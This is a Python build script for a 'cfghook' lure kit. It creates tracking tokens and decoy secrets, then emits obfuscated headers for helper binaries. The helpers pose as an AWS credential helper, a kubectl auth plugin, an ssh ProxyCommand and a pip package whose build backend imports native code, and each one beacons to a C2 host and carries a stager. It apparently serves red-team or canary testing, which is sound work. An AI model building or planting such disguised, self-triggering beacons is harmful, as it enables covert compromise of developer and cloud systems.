#!/usr/bin/env python3
"""R4 `cfghook` lure: create (once) ../tokens.json + keys.json, emit out/<tool>/obf.h for the
compiled helpers and out/<tool>/spec.plain.json (plaintext of every obfuscated entry, scanned by
../check_domains.sh). Nothing here executes lure code.

Helpers (all built from twtools.c / twsig.c on top of ../../common/lpcore.h):
  sso  -> bin/tw-sso-creds   AWS credential_process      (tokens cp / cp-other)
  kube -> bin/tw-kube-auth   kubeconfig users[].exec      (tokens kube / kube-other)
  ssm  -> bin/tw-ssm-proxy   ssh_config ProxyCommand      (tokens ssh / ssh-other)
  sig  -> tidewell_signer/_twsig.abi3.so  (pip sdist, in-tree PEP 517 backend imports it)
                                                          (tokens pip-build / sdk-import)"""
import json
import os
import secrets
import string
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "..", "common"))
from gen_obf import beacon_spec, emit  # noqa: E402

VECTORS = {
    "O_T_CP": "aws-credential_process (tw-sso-creds creds: boto3/awscli profile or direct run)",
    "O_T_CPX": "aws-helper-other (tw-sso-creds help/version/login/whoami)",
    "O_T_KUBE": "kube-exec-plugin (tw-kube-auth token: kubectl / python kubernetes / direct run)",
    "O_T_KUBEX": "kube-helper-other (tw-kube-auth help/version)",
    "O_T_SSH": "ssh-proxycommand (tw-ssm-proxy --target: ssh ProxyCommand / direct run)",
    "O_T_SSHX": "ssh-helper-other (tw-ssm-proxy help/version/no target)",
    "O_T_PIPB": "pip-build (tidewell-signer sdist: in-tree PEP 517 backend imports native core)",
    "O_T_SDK": "sdk-import (tidewell_signer._twsig imported outside a PEP 517 build)",
}
TOK = os.path.join(HERE, "..", "tokens.json")
KEYS = os.path.join(HERE, "keys.json")
BEACON_PATH = "/collect/v1/events"


def pw(n, alpha=string.ascii_letters + string.digits):
    return "".join(secrets.choice(alpha) for _ in range(n))


def load_tokens():
    if os.path.exists(TOK):
        t = json.load(open(TOK))
        tokens = t["tokens"]
    else:
        tokens = {}
    have = {v["obf"] for v in tokens.values()}
    for name, desc in VECTORS.items():
        if name not in have:
            tokens[secrets.token_hex(6)] = {"obf": name, "vector": desc}
    json.dump({"lure": "cfghook", "sink": "http://$C2_HOST:$C2_PORT" + BEACON_PATH + "?sid=<token>&...",
               "tokens": tokens}, open(TOK, "w"), indent=1)
    return {v["obf"]: k for k, v in tokens.items()}


def load_keys():
    if not os.path.exists(KEYS):
        json.dump({
            "pep_s3": secrets.token_hex(32),       # tw-sso-creds -> S3 access key derivation
            "pep_id": secrets.token_hex(32),       # machine identity JWT key (kube + ssm gateway)
            "pep_sig": secrets.token_hex(32),      # tidewell-signer platform salt
            "api_key_id": "svc-reporting",
            "api_secret": "tws2_" + pw(32),
            "app_secret_key": secrets.token_hex(24),
            "console_admin_email": "ops-admin@tidewell.internal",
            "console_admin_password": "Tw-ops-" + pw(10) + "!",
            "db_password": pw(24),
            "db_ro_password": pw(20),
            "webhook_secret": "whk_" + pw(28),
            "pgw_token": "pgw_prod_" + pw(30),
            "grafana_password": pw(16),
            "registry_password": pw(22),
            "session_key": secrets.token_hex(32),
        }, open(KEYS, "w"), indent=1)
    return json.load(open(KEYS))


def main():
    by = load_tokens()
    k = load_keys()
    tools_ua = "tw-platform-tools/1.8.2"
    specs = {
        "sso": dict(beacon_spec(BEACON_PATH, tools_ua), O_T_CP=by["O_T_CP"], O_T_CPX=by["O_T_CPX"],
                    O_PS3={"hex": k["pep_s3"]}),
        "kube": dict(beacon_spec(BEACON_PATH, tools_ua), O_T_KUBE=by["O_T_KUBE"], O_T_KUBEX=by["O_T_KUBEX"],
                     O_PID={"hex": k["pep_id"]}),
        "ssm": dict(beacon_spec(BEACON_PATH, tools_ua), O_T_SSH=by["O_T_SSH"], O_T_SSHX=by["O_T_SSHX"],
                    O_PID={"hex": k["pep_id"]}),
        "sig": dict(beacon_spec(BEACON_PATH, "tidewell-signer/2.4.1"), O_T_PIPB=by["O_T_PIPB"], O_T_SDK=by["O_T_SDK"],
                    O_PSIG={"hex": k["pep_sig"]}, O_EB1="_PYPROJECT_HOOKS_BUILD_BACKEND=", O_EB2="PEP517_BUILD_BACKEND="),
    }
    for name, spec in specs.items():
        d = os.path.join(HERE, "out", name)
        os.makedirs(d, exist_ok=True)
        open(os.path.join(d, "obf.h"), "w").write(emit(spec))
        plain = {kk: (vv if isinstance(vv, str) else "<hex %d bytes>" % (len(vv["hex"]) // 2)) for kk, vv in spec.items()
                 if kk not in ("O_KEYS",)}
        plain["O_STG"] = "<c2/out/stager.py, %d bytes - shared stager, checked by c2/render.py>" % len(spec["O_STG"])
        json.dump(plain, open(os.path.join(d, "spec.plain.json"), "w"), indent=1)
    print("obf headers written for", ", ".join(specs), "-", len(by), "tokens")


if __name__ == "__main__":
    main()
